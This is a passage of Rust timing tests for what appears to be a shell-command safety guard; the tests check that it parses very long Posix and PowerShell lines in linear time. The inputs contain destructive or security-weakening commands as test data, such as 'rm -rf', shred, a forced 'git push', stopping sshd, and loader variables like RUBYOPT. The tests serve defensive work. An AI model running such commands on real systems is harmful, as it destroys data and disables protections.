        assert_linear(what, Shell::Posix, &posix(), |size| {
            common::lines::long_pattern_copy(size, part, last)
        });
    }
    assert_linear(
        "echo x > /dev/fd/../fd/…",
        Shell::Posix,
        &posix(),
        |size| {
            format!(
                "echo x > /dev/fd/{}1",
                filled("../fd/", size, "echo x > /dev/fd/1".len())
            )
        },
    );
    assert_linear(
        "echo x > /dev/fd/../cwd/../stdout; …",
        Shell::Posix,
        &posix(),
        |size| filled("echo x > /dev/fd/../cwd/../stdout; ", size, 0),
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn appends_to_a_variable_a_program_reads_are_read_in_linear_time() {
    let _serial = serial();
    // `NAME+=x` joins x to each of the values the line gave the variable (up
    // to eight), and each value it makes is one the next append joins to: a
    // line of appends made values as long as the line has appends, eight to
    // each, so the work grew with the square of the line, and each program
    // that reads them all (here sixteen of them) read the square of the line
    // again. A value is not joined past the bytes a line may hold in one: it
    // is only known when it runs.
    let (shell, paths) = (Shell::Posix, posix());
    for part in [
        "TF_CLI_ARGS+=b; ",
        "export TF_CLI_ARGS_apply+=bc; ",
        "TF_CLI_ARGS+=bbbbbbbbbbbbbbbb; ",
        "export TF_CLI_ARGS+=bbbbbbbbbbbbbbbb; ",
    ] {
        assert_linear(
            &format!("{part}… terraform apply"),
            shell,
            &paths,
            |size| format!("{}terraform apply", filled(part, size, 64)),
        );
        let applies = "terraform apply; ".repeat(16);
        assert_linear(
            &format!("{part}… terraform apply; x16"),
            shell,
            &paths,
            |size| format!("{}{applies}", filled(part, size, applies.len() + 64)),
        );
    }
    // An append looks back to the newest value the line surely gave its
    // variable, through the values of other variables between, however many
    // (a line of appends that may not run has no such value to stop at): the
    // looking is paid for by the values the line noted, not once more for
    // each append.
    let names = [
        "PAGER",
        "EDITOR",
        "VISUAL",
        "GIT_PAGER",
        "GIT_EDITOR",
        "MANPAGER",
        "SUDO_EDITOR",
    ];
    let others: String = (0..70)
        .map(|at| [names[at % names.len()], "=a", &at.to_string(), "; "].concat())
        .collect();
    for part in [
        "if c; then GIT_SSH_COMMAND+=b; fi; ",
        "GIT_SSH_COMMAND=ssh; GIT_SSH_COMMAND+=' -o x'; ",
        "if c; then export TF_CLI_ARGS+=b; fi; ",
    ] {
        assert_linear(
            &format!("{others}{part}… git fetch"),
            shell,
            &paths,
            |size| format!("{others}{}git fetch", filled(part, size, others.len() + 64)),
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_copy_from_a_bucket_with_many_unknown_options_is_read_in_linear_time() {
    let _serial = serial();
    // An option the guard does not know the arity of may have taken the
    // word after it, so any word that is not a bucket's may be where the
    // copy lands, and each is read as the destination. The names of the
    // files were made distinct for each destination again (a set of every
    // source, once for each of thousands of destinations): 0.7 s at 64 KB,
    // 10 times as long as at 16 KB. And different words, each read with each
    // name, took seconds (9.5 s at 14 KB, counted now: `MAX_ITEM_PAIRS` in
    // `detect/files/items.rs`).
    let (shell, paths) = (Shell::Posix, posix());
    for (head, option) in [
        ("aws s3 cp ", "--zz x "),
        ("aws s3 sync ", "--zz x "),
        ("gsutil cp ", "--zz x "),
        ("gcloud storage cp ", "--zz x "),
        ("azcopy cp ", "--zz x "),
        ("rclone copy ", "--zz x "),
    ] {
        assert_linear(&format!("{head}{option}… x y"), shell, &paths, |size| {
            format!("{head}{}x y", filled(option, size, 64))
        });
    }
    for head in ["aws s3 cp ", "gsutil cp ", "gcloud storage cp "] {
        assert_linear(
            &format!("{head}--zz a0 --zz a1 … x y"),
            shell,
            &paths,
            |size| {
                let mut line = String::from(head);
                let mut at = 0;
                while line.len() + 64 < size {
                    let _ = write!(line, "--zz a{at} ");
                    at += 1;
                }
                line + "x y"
            },
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn assignments_of_a_counter_and_commands_after_variables_a_program_reads_are_read_in_linear_time() {
    let _serial = serial();
    // `$RANDOM` is a number where the line names it only to read it, which
    // the guard found by searching the line for the name: once for each
    // assignment that reads it, so the work grew with the square of the line
    // (11 times as long at 64 KB as at 16 KB). And a command asked which
    // library the line made it load, through every value the line noted of
    // the variables a program reads, so a line that set one of them (here
    // `PAGER`, and a `GIT_SSH_COMMAND` that may not run) before each command
    // read the square of the line too.
    let (shell, paths) = (Shell::Posix, posix());
    for (part, last) in [
        ("D=/x/$RANDOM; ", "echo hi"),
        ("D=/x/$RANDOM; ", "rm -rf $D"),
        ("ZIPOPT=-q$RANDOM; ", "zip x"),
        ("D=${RANDOM}; ", "echo hi"),
    ] {
        assert_linear(&format!("{part}… {last}"), shell, &paths, |size| {
            format!("{}{last}", filled(part, size, 64))
        });
    }
    assert_linear(
        "if c; then GIT_SSH_COMMAND+=b; fi; ls; …",
        shell,
        &paths,
        |size| {
            let part = "if c; then GIT_SSH_COMMAND+=b; fi; ls; ";
            format!("{}ls", filled(part, size, 64))
        },
    );
    // Each git asked for the commands the line's variables name, and for
    // the config the line gives it through its environment, through every
    // value the line noted (#429): it follows the values of those variables
    // only, to a bound.
    for part in [
        "if c; then GIT_SSH_COMMAND+=b; fi; git fetch; ",
        "if c; then PAGER=less; fi; git log; ",
        "if c; then RSYNC_RSH=ssh; fi; git log; ",
    ] {
        assert_linear(&format!("{part}…"), shell, &paths, |size| {
            format!("{}git fetch", filled(part, size, 64))
        });
    }
    // Each value differs, so each is noted, and each command that follows
    // asks for the library the line made it load.
    assert_linear("PAGER=a0; ls; PAGER=a1; ls; …", shell, &paths, |size| {
        let mut line = String::new();
        let mut at = 0;
        while line.len() + 64 < size {
            let _ = write!(line, "PAGER=a{at}; ls; ");
            at += 1;
        }
        line + "ls"
    });
    // The config git reads from its environment is read for each git command
    // from the values the line gave it: each is read once for it, and a
    // variable of many values is read to the first 64.
    for (name, part) in [
        (
            "GIT_CONFIG_PARAMETERS",
            "if c; then GIT_CONFIG_PARAMETERS=\"'user.name=a'\"; fi; git log; ",
        ),
        (
            "GIT_CONFIG_VALUE_0",
            "if c; then GIT_CONFIG_VALUE_0=a; fi; if c; then GIT_CONFIG_VALUE_0=b; fi; git log; ",
        ),
    ] {
        assert_linear(&format!("{name}: {part}…"), shell, &paths, |size| {
            let head =
                "export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.name GIT_CONFIG_VALUE_0=s; ";
            format!("{head}{}git log", filled(part, size, head.len() + 64))
        });
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_format_printed_into_a_variable_once_for_each_word_is_read_in_linear_time() {
    let _serial = serial();
    // `printf -v NAME FORMAT WORDS…` prints the format again for each word
    // it has no place for, so a format of half the line and as many words as
    // fit in the other half print the square of the line. What a variable a
    // program reads is given by it is not built past the length limit: the
    // value is only known when it runs.
    let (shell, paths) = (Shell::Posix, posix());
    for name in ["TF_CLI_ARGS", "ZIPOPT"] {
        let head = format!("printf -v {name} '");
        assert_linear(
            &format!("printf -v {name} '<format>%s' a a …"),
            shell,
            &paths,
            |size| {
                let format = "A".repeat(size / 2 - 64);
                let words = filled("a ", size / 2, 64);
                format!("{head}{format}%s' {words}; terraform apply")
            },
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_long_value_used_many_times_is_read_in_linear_time() {
    let _serial = serial();
    // The readings of a command with the values of its variables are counted
    // in words, and a word is as long as its value: a value of half the line
    // that the other half uses as often as it fits was copied in full for
    // each use, so the work grew with the square of the line. The bytes the
    // readings copy are counted too, and past them the line is `unknown`.
    let (shell, paths) = (Shell::Posix, posix());
    assert_linear("M=<half the line>; echo $M $M …", shell, &paths, |size| {
        let value = "a".repeat(size / 2 - 64);
        format!("M={value}; echo{}", filled(" $M", size / 2, 64))
    });
    assert_linear(
        "M=\"<half the line>\"; echo \"$M\" \"$M\" …",
        shell,
        &paths,
        |size| {
            let value = "a".repeat(size / 2 - 64);
            format!("M=\"{value}\"; echo{}", filled(" \"$M\"", size / 2, 64))
        },
    );
    assert_linear(
        "M=\"<half the line>\"; cd \"$M\"; cat \"$M\"; …",
        shell,
        &paths,
        |size| {
            let value = "a".repeat(size / 2 - 64);
            format!(
                "M=\"{value}\"; {}",
                filled("cd \"$M\"; cat \"$M\"; ", size / 2, 64)
            )
        },
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_long_folder_kept_after_a_cd_is_read_in_linear_time() {
    let _serial = serial();
    // A folder past what the guard follows keeps its whole text, and every
    // command after the `cd` held a copy of it: a folder of half the line
    // with commands in the other half copied half the line for each, so the
    // memory grew with the square of the line, 286 MB at the limit (held in
    // `memory.rs`, and by the count of copies in `unit.rs`'s own tests).
    // The time of the copies was small beside the parse, so these rows hold
    // the time of such a line to what it is.
    type Enter = fn(&str) -> String;
    let (shell, paths) = (Shell::Posix, posix());
    let rows: [(&str, Enter, &str); 7] = [
        ("cd <half the line>; ls; …", |d| format!("cd {d}; "), "ls; "),
        (
            "cd <half the line> || true; ls; …",
            |d| format!("cd {d} || true; "),
            "ls; ",
        ),
        (
            "cd <half the line>; touch x; cat y; …",
            |d| format!("cd {d}; "),
            "touch x; cat y; ",
        ),
        (
            "cd <half the line>; ./run.sh; …",
            |d| format!("cd {d}; "),
            "./run.sh; ",
        ),
        (
            "f() { ls; }; cd <half the line>; f; …",
            |d| format!("f() {{ ls; }}; cd {d}; "),
            "f; ",
        ),
        (
            "M=<half the line>; cd \"$M\"; ls; …",
            |d| format!("M={d}; cd \"$M\"; "),
            "ls; ",
        ),
        (
            "cd \"$HOME<half the line>\"; ls; …",
            |d| format!("cd \"$HOME{d}\"; "),
            "ls; ",
        ),
    ];
    for (what, enter, unit) in rows {
        assert_linear(what, shell, &paths, |size| {
            let folder = format!("/{}", "a".repeat(size / 2 - 64));
            format!("{}{}", enter(&folder), filled(unit, size / 2, 64))
        });
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn values_only_known_when_they_run_are_read_in_linear_time() {
    let _serial = serial();
    // Each value only known when it runs is read once: as an output of
    // `dd`, an operand an option's value adds, a destination, and an
    // option that destroys or changes a setting, split into words or
    // starting with a `-`.
    let (shell, paths) = (Shell::Posix, posix());
    for (head, part, tail) in [
        ("dd if=a ", "of=$x bs=$b ", ""),
        ("tar -cf x.tar ", "--exclude $e -C $d ", "--remove-files"),
        ("tar -cf x.tar ", "\"--$x\" ", "src"),
        ("zip -m x.zip ", "-b $t ", "src"),
        ("shred ", "-n $n ", "x"),
        ("mv ", "-S $x ", "a b"),
        ("cp ", "--target-directory=\"$t\" ", "a"),
        ("git push ", "$f ", "origin main"),
        ("git push ", "\"-$f\" \"${x:---force}\" ", "origin main"),
        ("find ~ -name x ", "\"$a\" ", ""),
        ("docker image prune ", "$f ", ""),
        ("terraform apply ", "$f ", ""),
        ("iptables ", "-s $ip ", ""),
    ] {
        assert_linear(&format!("{head}{part}…"), shell, &paths, |size| {
            format!(
                "{head}{}{tail}",
                filled(part, size, head.len() + tail.len())
            )
        });
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn powershell_lines_scanned_for_a_refused_less_than_are_read_in_linear_time() {
    let _serial = serial();
    // Each node's own text is scanned once for a `<` PowerShell refuses
    // (`refused_input` in `powershell.rs`): a quote that runs on past a
    // child, a `<` inside a substitution in a string, and a `<` the grammar
    // reads as a redirect over and over.
    let (shell, paths) = (Shell::PowerShell, paths_for(Shell::PowerShell));
    for (head, part, tail) in [
        ("echo ", "a\"$a<\" ", ""),
        ("echo \"", "$(1)<", "\""),
        ("echo ", "< ", ""),
    ] {
        assert_linear(&format!("{head}{part}…"), shell, &paths, |size| {
            format!(
                "{head}{}{tail}",
                filled(part, size, head.len() + tail.len())
            )
        });
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn loops_and_function_bodies_that_run_again_elsewhere_are_read_in_linear_time() {
    let _serial = serial();
    // Each unit and redirect of a loop with a `cd`, or of a function body a
    // `cd` comes after, is judged once more from a folder only known when it
    // runs, and from the few folders the walk knows it runs from (where each
    // call is made, where a loop's body ends), however many loops and bodies
    // it is nested in and however many calls there are.
    let (shell, paths) = (Shell::Posix, posix());
    for (what, head, part) in [
        (
            "f() { … }; cd …; f; cd …; f…",
            "f() { rm -rf b > o < i; }; ",
            "cd d; f; cd /e; f; ",
        ),
        (
            "for … f … cd …",
            "f() { rm -rf b > o; }; for i in 1 2; do ",
            "f; cd /a; f; cd b; ",
        ),
        (
            "TRAPEXIT() { … }; cd …",
            "TRAPEXIT() { rm -rf b > o; }; ",
            "cd /a || cd b; ",
        ),
        // Every call is made before the `cd`.
        (
            "f() { … }; f; cd …; ls…",
            "f() { rm -rf b > o; }; ",
            "f; cd d; ls; ",
        ),
        // A use of an alias with words runs its last command with them.
        (
            "alias x='…' y=x; cd …; y ……",
            "alias x='rm -rf b' y=x; ",
            "cd d; y c > o; ",
        ),
    ] {
        assert_linear(what, shell, &paths, |size| {
            let tail = if head.contains(" do ") { "done" } else { "" };
            format!(
                "{head}{}{tail}",
                filled(part, size, head.len() + tail.len())
            )
        });
    }
    for (what, part, tail) in [
        (
            "for … cd …; done…",
            "for i in 1 2; do rm -rf b > o; cd x; done; ",
            "",
        ),
        ("f() { … }…; cd /", "f() { rm -rf b > o; }; ", "cd /"),
        (
            "f() { … cd …; }; f…",
            "f() { rm -rf b > o; cd x; }; f; ",
            "",
        ),
        // zsh's `repeat` runs its body again, as a loop does.
        (
            "repeat 2 { … cd …; }…",
            "repeat 2 { rm -rf b > o; cd x; }; ",
            "",
        ),
        (
            "repeat 2 do … cd …; done…",
            "repeat 2 do rm -rf b > o; cd x; done; ",
            "",
        ),
        // A short `repeat` repeats the chain its command starts: each one
        // in the chain is a body to the end of it.
        (
            "repeat 2 a && … cd …",
            "repeat 2 rm -rf b > o && cd x && ",
            "ls",
        ),
        // An alias's value is a body too, read from where it is used.
        ("alias x='…'…; cd /", "alias x='rm -rf b > o'; x; ", "cd /"),
        (
            "alias x='… cd …'; x…",
            "alias x='rm -rf b > o; cd x' y=ls; x; ",
            "",
        ),
        // What a here-string on a loop runs is read from where it starts.
        (
            "while …; do cd ..; done <<< \"$(…)\"…",
            "while read l; do cd ..; done <<< \"$(rm -rf b)\"; ",
            "",
        ),
        // With `autocd` on, a command of one word is a `cd`.
        ("setopt autocd; a; b…", "setopt autocd; a; rm -rf b; ", ""),
        (
            "alias x='…' y=x; y ……",
            "alias x='rm -rf b' y=x; y c > o; ",
            "",
        ),
        // A body may run after the line turns it on.
        (
            "f() { a; … }; setopt autocd; f…",
            "f() { a; rm -rf b; }; setopt autocd; f; ",
            "",
        ),
    ] {
        assert_linear(what, shell, &paths, |size| {
            format!("{}{tail}", filled(part, size, tail.len()))
        });
    }
    for (what, open, close) in [
        ("while x; do … (100 deep)", "while x; do ", "done; "),
        ("f() { f() { … (100 deep)", "f() { ", "}; "),
    ] {
        let (open, close) = (open.repeat(100), close.repeat(100));
        assert_linear(what, shell, &paths, |size| {
            let slack = open.len() + close.len() + 6;
            format!(
                "{open}{}cd /; {close}",
                filled("rm -rf b > o < i; ", size, slack)
            )
        });
    }
    // The grammar reads a `repeat`'s body as the commands after it, so its
    // bodies nest as deep as the line is long.
    for (what, open, close) in [
        (
            "repeat 2 { … (nested to the length)",
            "repeat 2 { rm -rf b > o; cd x; ",
            "}; ",
        ),
        (
            "repeat 2 do … (nested to the length)",
            "repeat 2 do rm -rf b > o; cd x; ",
            "done; ",
        ),
        // Inside a loop the grammar reads, whose `done` it pairs with the
        // innermost `do`.
        (
            "for … do repeat 2 { … (nested to the length)",
            "for i in 1; do repeat 2 { rm -rf b > o; cd x; ",
            "}; done; ",
        ),
        (
            "for … do repeat 2 do … (nested to the length)",
            "for i in 1; do repeat 2 do rm -rf b > o; cd x; ",
            "done; done; ",
        ),
    ] {
        assert_linear(what, shell, &paths, |size| {
            let deep = size / (open.len() + close.len());
            format!("{}{}", open.repeat(deep), close.repeat(deep))
        });
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn machine_settings_given_many_patterns_names_or_options_are_read_in_linear_time() {
    let _serial = serial();
    // Each unit pattern is tested against the units that protect the
    // machine and the ones it needs, each name copied into a folder against
    // the files SELinux reads (the folder placed once), each service folder
    // named as `.` placed where it lands, and each option of a settings
    // program read once: a line at the length limit of them is read in time
    // that grows with its length. Each row is the shell, the part repeated,
    // the head and the tail.
    let rows = [
        (
            Shell::Posix,
            ("'*a*b*c*d*e*f*g*h*i*j*k*l*m*n*o*p' ", "systemctl stop ", ""),
        ),
        (Shell::Posix, ("'[a-z]?*[0-9]' ", "systemctl edit ", "")),
        (Shell::Posix, ("? ", "systemctl stop ", "")),
        (Shell::Posix, ("d*@x* ", "sv down ", "")),
        (Shell::Posix, ("conf* ", "cp ", " /etc/selinux/")),
        (Shell::Posix, ("s* ", "cp -r ", " /etc/")),
        (Shell::Posix, ("$x ", "auditctl -k ", "")),
        (Shell::Posix, ("-v ", "efibootmgr ", "")),
        (Shell::Posix, ("-nv ", "iptables ", "")),
        (Shell::Posix, ("a=b ", "sysctl ", "")),
        (Shell::Posix, ("x ", "semanage fcontext ", "")),
        (Shell::Posix, ("--info ALL ", "grubby ", "")),
        (Shell::PowerShell, ("x ", "service ", " stop")),
        (Shell::Posix, ("$x ", "service ", " sshd onedisable")),
        (Shell::Posix, ("-j x ", "service ", " sshd stop")),
        (Shell::Posix, (". ", "cd /etc/service/sshd && sv down ", "")),
        (
            Shell::Posix,
            (". ", "cd /run/service/sshd && s6-svc -d ", ""),
        ),
        (Shell::Posix, ("'d*@x*' ", "rcctl stop ", "")),
        (Shell::Posix, ("x_enable=YES ", "sysrc ", "")),
        (Shell::Posix, ("-wd ", "s6-svc ", " /run/service/x")),
        (Shell::Posix, ("d*@x* ", "s6-rc -d change ", "")),
        (Shell::Posix, ("--force ", "dinitctl ", " stop x")),
        (Shell::Posix, ("-v ", "insserv ", " x")),
        (Shell::Posix, ("start 20 2 . ", "update-rc.d x ", "")),
        (Shell::Posix, ("'d*@x*' ", "brew services stop ", "")),
        (Shell::Posix, ("-a ", "nsenter ", " true")),
    ];
    for (shell, (part, head, tail)) in rows {
        assert_linear(
            &format!("{head}{part}…{tail} in {shell:?}"),
            shell,
            &paths_for(shell),
            |size| {
                format!(
                    "{head}{}{tail}",
                    filled(part, size, head.len() + tail.len())
                )
            },
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn writers_given_many_files_commands_or_libraries_are_read_in_linear_time() {
    let _serial = serial();
    // Each file, ex command, option and library is read once: ex commands
    // joined by bars, a `:g` that runs many, a long pattern, many `-c`
    // options, awk's `@include`s and operands, and certutil's operands.
    let (shell, paths) = (Shell::Posix, posix());
    for (head, part, tail) in [
        ("ex -sc '", "s/a/b/|", "wq' a"),
        ("ex -sc 'g/x/", "d|", "' a"),
        ("ex -sc '%s/", "\\/a", "/b/|wq' a"),
        ("vim -es ", "-c wq ", "a"),
        ("vim -es ", "a b ", ""),
        ("awk '", "@include \"inplace\" ", "1' a"),
        ("awk -i inplace 1 ", "a x=1 ", ""),
        ("sort a | sponge ", "a ", ""),
        ("certutil -decode a ", "b ", ""),
    ] {
        assert_linear(&format!("{head}{part}…"), shell, &paths, |size| {
            format!(
                "{head}{}{tail}",
                filled(part, size, head.len() + tail.len())
            )
        });
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
#[expect(
    clippy::too_many_lines,
    reason = "one test over many cases, read top to bottom"
)]
fn ruby_given_many_libraries_load_paths_and_folders_is_read_in_linear_time() {
    let _serial = serial();
    // Each `-r` is looked up in each `-I` folder, and each `-C` moves from the
    // one before: the lookups and the moves are counted, and past a count the
    // line is read once, so the time grows with the line and no faster.
    let (shell, paths) = (Shell::Posix, posix());
    let half = |size: usize, first: &str, second: &str, tail: &str| {
        let each = (size - tail.len() - 8) / 2;
        format!(
            "ruby{}{}{tail}",
            filled(first, each, 0),
            filled(second, each, 0)
        )
    };
    for (what, first, second) in [
        ("libraries after load paths", " -Ia", " -rx"),
        ("load paths after libraries", " -rx", " -Ia"),
        ("folders after load paths", " -Ia", " -C a"),
        ("libraries after folders", " -C a", " -rx"),
        ("libraries and folders", " -rx -C a", " -Ia -X b"),
    ] {
        assert_linear(what, shell, &paths, |size| {
            half(size, first, second, " x.rb")
        });
    }
    assert_linear(
        "one list of load paths and libraries",
        shell,
        &paths,
        |size| {
            let each = (size - 16) / 2;
            format!(
                "ruby -I {}{} x.rb",
                filled("a:", each, 0),
                filled(" -rx", each, 0)
            )
        },
    );
    assert_linear("folders", shell, &paths, |size| {
        format!("ruby{} x.rb", filled(" -C a", size, 8))
    });
    assert_linear("folders with a project", shell, &paths, |size| {
        format!("ruby{} -rbundler/setup x.rb", filled(" -C ..", size, 24))
    });
    assert_linear("configuration files of gem", shell, &paths, |size| {
        format!("gem list{}", filled(" --config-file x", size, 8))
    });
    assert_linear("a variable set in many spellings", shell, &paths, |size| {
        format!(
            "{}ruby -rbundler/setup x.rb",
            filled("Bundle_Gemfile=a bundle_gemfile=b ", size, 32)
        )
    });
    assert_linear("a variable exported many times", shell, &paths, |size| {
        format!(
            "{}ruby -rbundler/setup x.rb",
            filled("export bundle_gemfile=a; ", size, 32)
        )
    });
    // Each `ruby -e` is read as code: the line holds as many as it can.
    for (what, part) in [
        ("commands of ruby -e", "ruby -e 'p 1'; "),
        (
            "commands of ruby -e that read a file",
            "ruby -e \"File.read('a')\"; ",
        ),
        ("commands of ruby -e with arguments", "ruby -e 'p 1' x y; "),
    ] {
        assert_linear(what, shell, &paths, |size| filled(part, size, 0));
    }
    // A word that opens brace after brace and closes none is read for a brace
    // expansion once, as an argument and as the program.
    assert_linear("braces opened in an argument", shell, &paths, |size| {
        format!("ruby -e 'p 1' '{}'", filled("{{a..", size, 16))
    });
    assert_linear("braces opened in a program", shell, &paths, |size| {
        format!("'{}' x", filled("{{a..", size, 8))
    });
    assert_linear(
        "braces opened in a word of an argument",
        shell,
        &paths,
        |size| format!("ruby -e 'p 1' {}", filled("{{a..", size, 16)),
    );
    assert_linear(
        "braces opened in a word of a program",
        shell,
        &paths,
        |size| format!("{} x", filled("{{a..", size, 8)),
    );
    // Each call with an assignment in front of it is checked against the
    // functions the line defines, once.
    assert_linear("prefixed calls of many functions", shell, &paths, |size| {
        let each = (size - 40) / 2;
        let mut line = String::new();
        let mut at = 0;
        while line.len() < each {
            let _ = write!(line, "f{at}() {{ :; }}; ");
            at += 1;
        }
        let mut call = 0;
        while line.len() < 2 * each {
            let _ = write!(line, "A=1 f{} ; ", call % at);
            call += 1;
        }
        format!("{line}trap 'ruby -e \"p 1\"' EXIT")
    });
    assert_linear("prefixed calls of a late function", shell, &paths, |size| {
        format!("{}f() {{ ruby -e 'p 1'; }}", filled("A=1 f; ", size, 32))
    });
    // Each value of a variable Ruby loads code through is judged once, for the
    // many commands after it that see it.
    for (what, name, value) in [
        ("JRUBY_OPTS set many times", "JRUBY_OPTS", "-w"),
        ("GEM_HOME set many times", "GEM_HOME", "lib"),
        ("RUBYOPT set many times", "RUBYOPT", "-rx"),
        ("BUNDLE_GEMFILE set many times", "BUNDLE_GEMFILE", "G"),
    ] {
        assert_linear(what, shell, &paths, |size| {
            let each = (size - 64) / 2;
            let mut line = String::new();
            let mut at = 0;
            while line.len() < each {
                let _ = write!(line, "export {name}={value}{at}; ");
                at += 1;
            }
            line.push_str(&filled("x; ", each, 0));
            line
        });
    }
    // Values noted one by one and commands that move the line: each command
    // is read against the few values Ruby reads, not all that were noted.
    let powershell = paths_for(Shell::PowerShell);
    let many = |size: usize, set: &dyn Fn(usize) -> String, run: &dyn Fn(usize) -> String| {
        let each = (size - 64) / 2;
        let mut line = String::new();
        let mut at = 0;
        while line.len() < each {
            line.push_str(&set(at));
            at += 1;
        }
        while line.len() < 2 * each {
            line.push_str(&run(at));
            at += 1;
        }
        line
    };
    assert_linear(
        "a variable set many times, then folders",
        shell,
        &paths,
        |size| {
            many(size, &|at| format!("export TF_CLI_ARGS_a=v{at}; "), &|at| {
                format!("cd /d{at}; x; ")
            })
        },
    );
    assert_linear(
        "a variable set and a folder, interleaved",
        shell,
        &paths,
        |size| {
            let mut line = String::new();
            let mut at = 0;
            while line.len() < size - 64 {
                let _ = write!(line, "export TF_CLI_ARGS_a=v{at}; cd /d{at}; x; ");
                at += 1;
            }
            line
        },
    );
    assert_linear(
        "a variable set many times, then subshells",
        shell,
        &paths,
        |size| {
            many(size, &|at| format!("export TF_CLI_ARGS_a=v{at}; "), &|at| {
                format!("(cd /d{at}; x); ")
            })
        },
    );
    assert_linear(
        "a variable set many times, then folders, in PowerShell",
        Shell::PowerShell,
        &powershell,
        |size| {
            many(size, &|at| format!("$env:TF_CLI_ARGS_a='v{at}'; "), &|at| {
                format!("cd C:\\d{at}; x; ")
            })
        },
    );
    assert_linear(
        "loader values set, then many commands",
        shell,
        &paths,
        |size| {
            let mut line = String::new();
            for at in 0..64 {
                let _ = write!(line, "export RUBYLIB=/w{at}; ");
            }
            line.push_str(&filled("x; ", size, line.len() + 8));
            line
        },
    );
    // A value of many parts is only known when it runs, judged once, and so
    // is a line of many values, in every spelling of the name.
    let tail = |size: usize, head: &str| {
        let mut line = head.to_string();
        line.push_str(&filled("x; ", size, head.len() + 8));
        line
    };
    assert_linear("a long list in RUBYLIB", shell, &paths, |size| {
        tail(
            size,
            &format!("export RUBYLIB={}; ", filled("a:", size / 2, 0)),
        )
    });
    assert_linear(
        "a long list in RUBYLIB, in PowerShell",
        Shell::PowerShell,
        &powershell,
        |size| {
            tail(
                size,
                &format!("$env:RUBYLIB='{}'; ", filled("a;", size / 2, 0)),
            )
        },
    );
    assert_linear("many load paths in RUBYOPT", shell, &paths, |size| {
        tail(
            size,
            &format!("export RUBYOPT='{}'; ", filled("-Ia ", size / 2, 0)),
        )
    });
    assert_linear("many libraries in RUBYOPT", shell, &paths, |size| {
        tail(
            size,
            &format!("export RUBYOPT='{}'; ", filled("-r./a ", size / 2, 0)),
        )
    });
    assert_linear("64 values of many parts", shell, &paths, |size| {
        let part = filled("a:", size / 2 / 64, 0);
        let mut head = String::new();
        for at in 0..64 {
            let _ = write!(head, "export RUBYLIB=a{at}:{part}; ");
        }
        tail(size, &head)
    });
    assert_linear(
        "a long list in one word of RUBYOPT",
        shell,
        &paths,
        |size| {
            tail(
                size,
                &format!("export RUBYOPT='-I{}'; ", filled("/a:", size / 2, 0)),
            )
        },
    );
    assert_linear(
        "a long list with one semicolon in RUBYLIB",
        shell,
        &paths,
        |size| {
            tail(
                size,
                &format!("export RUBYLIB='{};'; ", filled("/a:", size / 2, 0)),
            )
        },
    );
    assert_linear(
        "a long list in a word of RUBYOPT, in PowerShell",
        Shell::PowerShell,
        &powershell,
        |size| {
            tail(
                size,
                &format!("$env:RUBYOPT='-I{}'; ", filled("C:/a;", size / 2, 0)),
            )
        },
    );
    assert_linear("the most parts of a few values", shell, &paths, |size| {
        let mut head = String::new();
        for at in 0..4 {
            let _ = write!(head, "export RUBYLIB=a{at}:{}; ", "a:".repeat(6));
        }
        tail(size, &head)
    });
    assert_linear("the most options of a few values", shell, &paths, |size| {
        let mut head = String::new();
        for at in 0..3 {
            let _ = write!(head, "export RUBYOPT='{}'; ", format!("-I{at} ").repeat(10));
        }
        tail(size, &head)
    });
    assert_linear(
        "every spelling of a loader, past the count",
        shell,
        &windows(),
        |size| {
            let mut head = String::new();
            let mut at = 0;
            while head.len() < size / 2 {
                let _ = write!(head, "export RubyLib=v{at}; export RUBYLIB=w{at}; ");
                at += 1;
            }
            tail(size, &head)
        },
    );
    assert_linear("a library of many parts", shell, &paths, |size| {
        format!("ruby -r{}bundler/setup x.rb", filled("a/../", size, 32))
    });
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn traps_that_set_the_variables_ruby_loads_code_through_are_read_in_linear_time() {
    let _serial = serial();
    // The values a `DEBUG` trap gives are in the environment of each command
    // after it: the commands are given the distinct values, capped, once
    // each, however many traps there are and however deep they are nested.
    let (shell, paths) = (Shell::Posix, posix());
    for at in 0..3 {
        let what = common::lines::loader_trap_runs(64 * 1024)[at].0;
        assert_linear(what, shell, &paths, |size| {
            common::lines::loader_trap_runs(size)[at].1.clone()
        });
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn rspec_patterns_of_many_braces_or_alternatives_are_read_in_linear_time() {
    let _serial = serial();
    // A value of rspec's patterns is bounded before its braces are expanded:
    // one of any of these shapes is only known when it runs, however long. It
    // took up to 940 ms at the length limit, and 890 MB, when each group's
    // alternatives were copied before they were counted; a value of empty
    // alternatives, repeated, took minutes when they were not counted at all.
    let (shell, paths) = (Shell::Posix, posix());
    for at in 0..common::lines::rspec_pattern_shapes(64 * 1024).len() {
        let what = common::lines::rspec_pattern_shapes(64 * 1024)[at].0;
        assert_linear(what, shell, &paths, |size| {
            common::lines::rspec_pattern_shapes(size)[at].1.clone()
        });
    }
}

#[test]
#[cfg_attr(
